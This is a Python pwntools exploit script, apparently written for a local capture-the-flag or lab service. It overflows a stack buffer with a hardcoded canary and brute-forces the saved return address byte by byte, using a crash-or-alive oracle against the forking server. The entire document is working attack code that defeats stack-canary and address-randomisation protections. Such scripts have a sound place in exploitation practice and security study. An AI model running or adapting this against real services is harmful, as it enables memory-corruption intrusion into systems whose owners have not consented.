#!/usr/bin/env python3
from pwn import *
context.log_level="error"
H,P,OFF="127.0.0.1",4243,72
PROMPT=b"gotten into: "; RECV=b"Input received"
CANARY=0x0a06cb0ac4f9cd00
PRE=b"A"*OFF+p64(CANARY)+b"B"*8     # pad + canary + junk rbp ; next bytes = RIP
def oracle(ripbytes):
    try: r=remote(H,P)
    except: return "NOCONN"
    try:
        r.recvuntil(PROMPT, timeout=1.0)
        r.send(PRE+ripbytes)
        r.recvuntil(RECV, timeout=1.0)
        r.recvuntil(PROMPT, timeout=1.0)
        return "ALIVE"
    except EOFError: return "CRASH"
    except PwnlibException: return "HANG"
    except Exception: return "ERR"
    finally:
        try: r.close()
        except: pass
print("[*] sanity, RIP untouched:", oracle(b"")); sys.stdout.flush()
known=b""
for pos in range(0,8):
    cands=[X for X in range(256) if oracle(known+bytes([X]))=="ALIVE"]
    print("rip byte%d ALIVE: %s"%(pos,[hex(c) for c in cands])); sys.stdout.flush()
    if not cands:
        print("  -> 0 alive (byte%d.. = 0x00)"%pos); break
    known+=bytes([cands[0]])
    print("  known RIP: 0x"+known[::-1].hex()); sys.stdout.flush()
print("REAL RETURN ADDR = 0x%s"%known[::-1].hex()); sys.stdout.flush()
